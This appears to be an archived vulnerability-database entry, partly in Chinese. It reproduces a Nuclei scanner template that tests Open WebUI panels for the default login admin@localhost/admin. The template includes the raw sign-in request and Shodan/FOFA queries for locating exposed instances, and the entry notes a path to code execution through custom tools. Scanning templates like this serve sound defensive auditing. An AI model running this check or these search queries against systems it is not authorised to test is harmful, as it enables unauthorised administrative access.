---
title: 'openwebui-default-login: Open WebUI - Default Login'
cve: ''
severity: 高危
type: ''
vendor: openwebui
product: Open WebUI
published: '2025-11-21'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openwebui/openwebui-default-login.yaml
biupoc_url: https://poc.biu.life/ti/oVyN1IaTdKvSDizC7ZLtfoJGwpbhiiepij2ff3BpY-8rtG8OgOz7ZpBdBGL0irQT1pbWarKkZP-pZ-HQ8SsXDRsh9Q
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openwebui/openwebui-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/open-webui-default-login_28155
- https://github.com/open-webui/open-webui/discussions/5889
- https://docs.openwebui.com/troubleshooting/password-reset/
- https://docs.openwebui.com/getting-started/quick-start/
- https://www.reddit.com/r/OpenWebUI/comments/1lfl116/need_help_installed_openwebui_on_windows_11_and/
- https://s4e.io/tools/open-webui-default-login-scanner
- https://github.com/open-webui/open-webui/issues/5888
- https://docs.openwebui.com/faq/
---

# openwebui-default-login: Open WebUI - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/oVyN1IaTdKvSDizC7ZLtfoJGwpbhiiepij2ff3BpY-8rtG8OgOz7ZpBdBGL0irQT1pbWarKkZP-pZ-HQ8SsXDRsh9Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Open WebUI
- **收录日期**：2025-11-21
- **PoC 状态**：Public

## 描述

Detected the presence of an OpenWebUI panel with default credentials (admin@localhost/admin). Successful authentication using these default credentials allows attackers to access the admin interface and potentially perform remote code execution by defining a custom "tool".

## PoC

```yaml
id: openwebui-default-login

info:
  name: Open WebUI - Default Login
  author: matejsmycka
  severity: critical
  description: |
    Detected the presence of an OpenWebUI panel with default credentials (admin@localhost/admin). Successful authentication using these default credentials allows attackers to access the admin interface and potentially perform remote code execution by defining a custom "tool".
  reference:
    - https://openwebui.com/
  metadata:
    verified: true
    max-request: 1
    shodan-query: http.favicon.hash:-286484075
    fofa-query: icon_hash:"-286484075"
  tags: default-login,vuln,openwebui

variables:
  username: admin@localhost
  password: admin

http:
  - raw:
      - |
        POST /api/v1/auths/signin HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

        {"email": "{{username}}", "password": "{{password}}"}

    matchers-condition: and
    matchers:
      - type: word
        words:
          - 'token":'
          - 'role":'
          - 'token_type":'
        condition: and

      - type: word
        part: content_type
        words:
          - application/json

      - type: status
        status:
          - 200
# digest: 4a0a0047304502205e53791f8593252e8486ef3a0614b34bf2619f522a906e36f7607886bd064129022100f03a1ba9ed0c1b1610cf8823587f944e7c09d86965a086cdd34e2c8b0d0d18b3:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_openwebui-default-login-open-webui-default-login.yaml`](../../pocs/2025/2025_openwebui-default-login-open-webui-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/openwebui/openwebui-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/openwebui/openwebui-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/open-webui-default-login_28155
- https://github.com/open-webui/open-webui/discussions/5889
- https://docs.openwebui.com/troubleshooting/password-reset/
- https://docs.openwebui.com/getting-started/quick-start/
- https://www.reddit.com/r/OpenWebUI/comments/1lfl116/need_help_installed_openwebui_on_windows_11_and/
- https://s4e.io/tools/open-webui-default-login-scanner
- https://github.com/open-webui/open-webui/issues/5888
- https://docs.openwebui.com/faq/
